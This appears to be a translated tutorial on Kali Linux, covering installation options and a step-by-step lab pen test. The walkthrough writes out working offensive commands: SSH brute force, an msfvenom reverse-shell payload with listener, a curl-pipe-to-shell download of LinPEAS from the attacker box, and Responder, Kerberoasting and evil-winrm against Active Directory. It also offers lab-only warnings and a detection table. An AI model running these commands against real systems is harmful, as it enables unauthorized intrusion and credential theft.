---
title: "Kali Linux: What It Is, Download, Install and How to Use"
description: "Kali Linux: which version to download, how to install it on PC, VirtualBox or USB, and the commands for a pen test, from port scans to Active Directory."
image: /kali-linux-distribuzione-pentest-ethical-hacking.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags:
  - Kali Linux
  - Penetration Testing
  - Ethical Hacking
  - Offensive Security
  - Security Tools
slug: kali-linux
keyword: kali linux
ai_label: translated
---
Kali Linux is a free Linux distribution based on Debian and built by Offensive Security for penetration testing, digital forensics and security research. The easiest way to start is the ready-made virtual machine: download it, open it in VirtualBox or VMware and log in with `kali` / `kali`. You need 2 GB of RAM for the desktop, or 8 if you use Burp Suite. The commands below apply to Kali 2026.4, the latest version as of December 31, 2026.

## What is Kali Linux and what is it used for?

Kali packs hundreds of preconfigured security tools into one system. Launched in 2013 as the successor to BackTrack, it is maintained by the company behind the OSCP, OSEP and OSWE certifications. It's used for:

- penetration testing of networks, web applications and systems, with the owner's permission;
- vulnerability assessment, that is, finding and ranking weaknesses;
- **forensic analysis and reverse engineering** of disks, memory and programs;
- **CTFs and study** on platforms such as HackTheBox and TryHackMe.

It isn't meant as an everyday system, and its developers advise against it for anyone who doesn't know Linux. You can still start with it if you run it in a virtual machine and learn the essential Linux commands first.

Three things to know right away:

- **It's legal** to install and use it. Attacking other people's systems without permission is a crime: in the US, the federal Computer Fraud and Abuse Act prohibits it.
- **It won't make you anonymous**: it doesn't hide your IP address.
- **It won't make you a hacker**: choosing the right tool and understanding the result is still your job.

> Use these tools only on systems you own, in a lab, or with written authorization.

## Kali Linux download: which version to get

Download your Kali Linux ISO or VM image only from the [official site](https://www.kali.org/get-kali/). If you're just starting, pick **Virtual Machines**; to install it on a disk, get the **Installer** ISO.

| Where you want to use it | What to download | What to know first |
| --- | --- | --- |
| VirtualBox, VMware, Hyper-V | Virtual Machines | The right choice to start |
| PC hard drive | Installer ISO, 64-bit | You need 20 GB; the guided install wipes the disk |
| USB stick | Live Boot ISO | Changes are lost on reboot unless you set up persistence |
| Windows, without VirtualBox | Kali for WSL | No Wi-Fi attacks |
| Mac with Apple chip | ARM64 Installer ISO | Runs in a virtual machine, for example with UTM |
| Raspberry Pi | ARM image for your model | Must be written to a microSD of at least 16 GB |
| Android phone | Kali NetHunter | Features depend on root |

Before using it, check that the ISO is intact. On Linux and macOS:

```bash
shasum -a 256 kali-linux-2026.4-installer-amd64.iso
```

On Windows:

```cmd
certutil -hashfile kali-linux-2026.4-installer-amd64.iso sha256
```

The result must match the checksum listed on the site exactly. If even one character differs, download the file again. To be sure the checksum list really comes from Kali, check its signature: with the official key already imported, `gpg --verify SHA256SUMS.gpg SHA256SUMS` should reply “Good signature”.

## How to install Kali Linux

### VirtualBox and VMware: the ready-made machine

1. Extract the downloaded archive with 7-Zip.
2. In VirtualBox, click **Add** and pick the `.vbox` file. In VMware, click **Open a Virtual Machine** and pick the `.vmx` file.
3. Assign at least 2 GB of RAM.
4. Start it and log in with user `kali` and password `kali`.
5. Take a snapshot: if you break something, you can roll back in a minute.

If the machine won't start, enable virtualization (Intel VT-x or AMD-V) in the BIOS. If the screen glitches, turn off 3D acceleration.

For Wi-Fi testing in a virtual machine, you need a USB adapter that supports monitor mode and packet injection.

### Kali Linux live: the bootable USB version

You need a USB stick of at least 8 GB, which will be erased. Open Etcher, choose the Live ISO with **Flash from file**, select the stick with **Select target** and click **Flash!**. Then restart and pick the stick from the boot menu. If the computer refuses it, turn off Secure Boot in the firmware settings.

To keep files and settings, you need a persistence partition, created separately. Then, at boot, choose **Live USB Persistence**.

### Kali Linux on Windows with WSL

Open PowerShell as administrator:

```powershell
wsl --install --distribution kali-linux
```

Restart your computer. On first launch, Kali asks you to create a user and password. The system is minimal, so you add tools later, using metapackages. Start from the terminal; if you also want the desktop, WSL 2 supports Win-KeX:

```bash
sudo apt update
sudo apt install -y kali-win-kex
kex --win -s
```

### Kali Linux in Docker

If you already have Docker, one command opens a Kali terminal in seconds:

```bash
docker run --tty --interactive kalilinux/kali-rolling
```

The image is nearly empty: inside the container, install the tools you need, for example `apt update && apt -y install kali-linux-headless`. It's fine for a quick terminal test. For the desktop, Wi-Fi or a full lab, a virtual machine is still better.

### Installing on disk and dual boot with Windows

Back up your files elsewhere first: a partition mistake can wipe everything. To keep Windows too, turn off fast startup, free at least 20 GB, and in the Installer pick the guided option that uses the largest contiguous free space. Secure Boot must be turned off, because the Kali kernel isn't signed. When the GRUB question appears, point to the disk yourself: without this step, Kali won't start.

### Changing the Kali Linux language and keyboard layout

You don't need a separate ISO for each language: in the Installer, choose your language on the first screen. The system language and the keyboard layout are two separate choices. In the ready-made VM, the keyboard is US English by default, and you change it like this:

```bash
sudo dpkg-reconfigure keyboard-configuration
sudo dpkg-reconfigure locales
```

In the second menu, select `en_US.UTF-8` (or your own locale), then restart.

### Kali Linux on Mac and MacBook Pro

With an Apple chip, create a virtual machine in UTM, choose **Virtualize** and use the ARM64 Installer ISO. With an Intel processor, use the 64-bit PC image instead.

### Kali Linux for Android: NetHunter

| Edition | What you need | What you get |
| --- | --- | --- |
| Rootless | No root | Terminal, Kali packages and desktop |
| Lite | Rooted phone | Plus NetHunter apps and Metasploit with database |
| Full | Root and a kernel for your model | Plus Wi-Fi injection and HID attacks, where the phone pretends to be a keyboard |

Start with Rootless: it works without root and doesn't void the warranty. The steps are in the [NetHunter documentation](https://www.kali.org/docs/nethunter/). Root, on the other hand, weakens protections and can void the warranty.

## Using Kali Linux: the first steps

### Kali Linux default password and updates

The password `kali` is public: change it right away, then update the system.

```bash
passwd
sudo apt update && sudo apt -y full-upgrade
```

Repeat the update regularly, but not during a test in progress. To see which version you have:

```bash
grep VERSION /etc/os-release
```

2026.4 came out on December 24, 2026, with kernel 7.2 and five new tools. If you already have Kali, you don't need a new ISO: just run the update command.

### Installing missing tools

A metapackage installs a whole group of tools. On WSL, start with the default one:

```bash
sudo apt install -y kali-linux-default
```

For a single category, use `kali-tools-web`, `kali-tools-passwords`, `kali-tools-wireless` or `kali-tools-forensics`. Avoid `kali-linux-everything`: it takes up a lot of space and slows every update.

## Kali Linux tools: which one to use at each stage

Start from the question, not the tool. The order follows the stages of an attack in the Cyber Kill Chain.

- **What is exposed?** [Nmap](/en/articles/nmap/) finds hosts and ports; [Shodan](/en/articles/shodan/) shows what is already visible on the Internet.
- **Are there known vulnerabilities?** OpenVAS and [Nessus](/en/articles/nessus/) look for them with automated scans; results must then be verified. Nessus isn't in Kali's repositories: download it from Tenable's site.
- **Is the web application secure?** [Burp Suite](/en/articles/burp-suite/) lets you inspect and modify requests, and SQLmap checks for SQL injection.
- **Do the passwords hold up?** [Hashcat](/en/articles/hashcat/) and John the Ripper work on hashes, and Hydra tests logins on network services.
- **Can the vulnerability be exploited?** Metasploit Framework collects exploits and payloads.
- **What is crossing the network?** [Wireshark](/en/articles/wireshark/) analyzes traffic; Bettercap and Ettercap simulate a man-in-the-middle attack in a lab.
- **How far can you get after access?** Impacket works on Windows protocols; NetExec, the successor to CrackMapExec, tests credentials and permissions across many hosts at once; Ligolo-ng and ProxyChains reach internal networks.
- **What happened on a machine?** Autopsy examines disks, and Volatility 3 examines memory.
- **What does a binary do?** Ghidra and GDB are for reverse engineering.

## Penetration testing with Kali Linux, step by step

Here is the full chain, from first contact to the internal network. `192.0.2.10` is the target and `192.0.2.50` is your Kali: put in your own addresses. The right lab machines are the deliberately vulnerable ones, on a VirtualBox **Host-only** network, which nobody can reach from outside.

![From scan to domain admin](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQ5MSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtLYWxpIHwgVGFyZ2V0IG1hY2hpbmUgfCBEb21haW4gY29udHJvbGxlciZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBQb3J0IGFuZCBzZXJ2aWNlIHNjYW4mcXVvdDssICZxdW90OzEgJmd0OyAyIHwgRXhwbG9pdCBvciBwYXNzd29yZCBmb3VuZCZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBSZXZlcnNlIHNoZWxsJnF1b3Q7LCAmcXVvdDsxICZndDsgMyB8IFRpY2tldCByZXF1ZXN0JnF1b3Q7LCAmcXVvdDszICZndDsgMSB8IEhhc2hlcyB0byBjcmFjayB3aXRoIEhhc2hjYXQmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNDkxIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxMDAiIHgyPSIxMDEuMzMzIiB5Mj0iNDc5IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjEwMCIgeDI9IjI4MCIgeTI9IjQ3OSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iMTAwIiB4Mj0iNDU4LjY2NyIgeTI9IjQ3OSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjY1LjIyNTMiIHk9IjExNCIgd2lkdGg9IjI1MC44ODMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTM2IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBQb3J0IGFuZCBzZXJ2aWNlIHNjYW48L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxNjMiIHgyPSIyNzYiIHkyPSIxNjMiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjQ1Ljc3MjciIHk9IjE4NyIgd2lkdGg9IjI4OS43ODgiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMjA5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBFeHBsb2l0IG9yIHBhc3N3b3JkIGZvdW5kPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMjM2IiB4Mj0iMjc2IiB5Mj0iMjM2IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxMDMuMzYiIHk9IjI2MCIgd2lkdGg9IjE3NC42MTMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMjgyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBSZXZlcnNlIHNoZWxsPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIzMDkiIHgyPSIxMDUuMzMzIiB5Mj0iMzA5IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxODkuODA0IiB5PSIzMzMiIHdpZHRoPSIxODAuMzkxIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzU1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBUaWNrZXQgcmVxdWVzdDwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjM4MiIgeDI9IjQ1NC42NjciIHkyPSIzODIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjExOS44OTEiIHk9IjQwNiIgd2lkdGg9IjMyMC4yMTkiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0MjgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjUuIEhhc2hlcyB0byBjcmFjayB3aXRoIEhhc2hjYXQ8L3RleHQ+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI0NTUiIHgyPSIxMDUuMzMzIiB5Mj0iNDU1IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxMDEuMzMzIiB5PSI2OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+S2FsaTwvdGV4dD4KICA8cmVjdCB4PSIxOTguNjY3IiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+VGFyZ2V0PC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODEuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+bWFjaGluZTwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkRvbWFpbjwvdGV4dD4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI4MS41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5jb250cm9sbGVyPC90ZXh0Pgo8L3N2Zz4K)

### Scanning: finding machines, ports and services

```bash
# Live machines on the network
sudo nmap -sn 192.0.2.0/24
# All TCP ports, then details for open ones only
sudo nmap -p- -oA ports 192.0.2.10
sudo nmap -sC -sV -p 21,80,445 -oA services 192.0.2.10
# Public exploits for the version found
searchsploit "vsftpd 2.3.4"
```

`-sV` identifies the program and its version, `-sC` runs the basic scripts, and `-oA` saves everything to a file. A searchsploit result is a lead: the distribution may have already patched the flaw without changing the version number. The other options are covered in the guide to [Nmap](/en/articles/nmap/).

### Attacking a website

Look for hidden pages first, then test the parameters. The wordlists are in `/usr/share/seclists`, once you've done `sudo apt install seclists`.

```bash
# Hidden pages and directories
ffuf -u http://192.0.2.10/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.bak -fc 404
# Dangerous files and weak configurations
nikto -host http://192.0.2.10
# SQL injection: list databases, from a request saved in Burp Suite
sqlmap -r request.txt --batch --dbs
```

A `.bak` is often a copy of a PHP file with the database password inside. Manual tests are done with [Burp Suite](/en/articles/burp-suite/); the rest is in the guide to SQLmap.

### Attacking passwords

```bash
# The rockyou list only needs extracting once
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
# SSH login attempts, four at a time, stop at the first correct password
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.0.2.10
# Hashes already captured: cracking runs on your own computer
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

Hydra is noisy and can lock accounts: check the attempt limit first. John and [Hashcat](/en/articles/hashcat/), on the other hand, run on your computer, and the target never notices.

### Exploits and reverse shells

A **reverse shell** is a terminal on the target that connects back to you. You prepare the file, start a listener, and run it on the lab machine.

```bash
# Linux file that connects back to your Kali on port 4444
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.0.2.50 LPORT=4444 -f elf -o shell.elf
# Listen on your Kali
nc -lvnp 4444
# Serve the current folder over HTTP so the target can download the file
python3 -m http.server 8000
```

If the version you found has a ready module, Metasploit does everything: `msfconsole -q`, then `search`, `use`, `set RHOSTS` and `run`.

### Privilege escalation: from user to root

Once inside, you're almost always a regular user. Run these commands on the target to look for a way to become root:

```bash
# Who you are and what you can run as root
id
sudo -l
# Programs that run with the owner's permissions
find / -perm -4000 -type f 2>/dev/null
# Automated check: LinPEAS, downloaded from your Kali
curl http://192.0.2.50:8000/linpeas.sh | sh
```

LinPEAS comes with `sudo apt install peass` and lives in `/usr/share/peass/linpeas`: start the web server from that folder. It marks the most likely paths in red and yellow.

### Windows and Active Directory

```bash
# Capturing NetNTLMv2 hashes on the network
sudo responder -I eth0 -v
# Shares readable with the account you found
nxc smb 192.0.2.0/24 -u user -p 'Password1' --shares
# Kerberoasting: service tickets, to crack later with Hashcat
impacket-GetUserSPNs lab.local/user:'Password1' -dc-ip 192.0.2.20 -request
# Map of attack paths to Domain Admin
bloodhound-python -d lab.local -u user -p 'Password1' -ns 192.0.2.20 -c All --zip
# Remote terminal, if the user can use WinRM
evil-winrm -i 192.0.2.10 -u user -p 'Password1'
```

The order follows a real attack: first a regular user, then services with weak passwords, and finally the path to domain admin. Each step has its own guide: Responder, Impacket and NetExec, the successor to CrackMapExec.

If you see another network from the compromised machine, Ligolo-ng or ProxyChains will get you into it. At the end, note the command, time and result: without them, the report can't be written.

## How to detect attacks made with Kali and defend against them

You can't simply block Kali: you detect what its tools do, and those tools run on other systems too.

| Attack | What you see in logs | First defense |
| --- | --- | --- |
| Scan | One source touches many ports or hosts | Reduce exposed services and update the rest |
| Brute force | Many failed logins, then one succeeds | Multi-factor authentication and attempt limits |
| Web attack | Bursts of unusual parameters and errors | Fix the application and filter requests |
| Man-in-the-middle | The gateway's MAC address changes | Dynamic ARP Inspection on switches |
| NTLM hash capture | Unexpected LLMNR and NBT-NS responses | Disable both protocols, which Responder exploits |

Collect logs in one central place and test the alerts with an authorized scan: if nothing fires, the rule needs fixing. To practice on the defense side, there's **Kali Purple**, a separate ISO with tools such as Suricata, Zeek and Elastic Security.

Protect your Kali too, since it holds credentials and reports. This command shows the listening ports and the program that opens them:

```bash
sudo ss -tulpn
```

## Frequently asked questions about Kali Linux

### Can I use Kali Linux as my main system?

You can, but it's not a good idea: it's built for testing, not daily use. Keep your own system and open Kali in a virtual machine.

### Kali Linux vs Parrot OS or Ubuntu: which is better?

Kali if you're preparing for Offensive Security certifications or doing penetration tests. Parrot OS has similar tools and suits general use better. Ubuntu is fine for learning Linux.

### Is 4 GB of RAM enough on my computer?

For the live USB, yes. For a virtual machine, it's too little, since the VM shares it with the host system.

### Why do hackers use Kali Linux?

Because it's widely used for penetration tests and training. It's not required, though: the same tools run on other distributions.

### Do I need to know how to program?

Not to start: you need the terminal and networking first. Bash and Python become useful for automating a check or understanding an exploit.

## Sources

- [Kali Linux: official images, installation and requirements](https://www.kali.org/get-kali/)
- [Kali Linux: release notes, who it's for, users and metapackages](https://www.kali.org/docs/introduction/should-i-use-kali-linux/)
- [Kali NetHunter: editions for Android](https://www.kali.org/docs/nethunter/)
